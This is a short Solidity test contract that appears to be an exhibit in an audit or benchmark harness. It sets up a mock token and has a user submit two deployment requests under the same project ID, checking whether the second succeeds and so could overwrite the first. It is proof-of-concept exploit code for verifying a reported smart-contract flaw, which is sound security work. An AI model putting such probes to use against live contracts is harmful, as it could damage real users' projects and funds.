// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L00_r1 is ExhibitHarness {
    address constant USER = address(0xBEEF);
    address constant FEE = address(0xFEE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE);
        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _victim(USER);
        _attacker(address(0xCAFE));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = bytes32(uint256(1));

        vm.startPrank(USER);
        bytes32 r1 = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "url1");
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid,
                "proposal",
                "url2"
            )
        );
        vm.stopPrank();

        // Claimed overwrite requires the second same-project request to succeed.
        assertTrue(ok, "second deployment request reverted; overwrite impossible");
        assertTrue(r1 != bytes32(0), "first request id zero");
    }
}
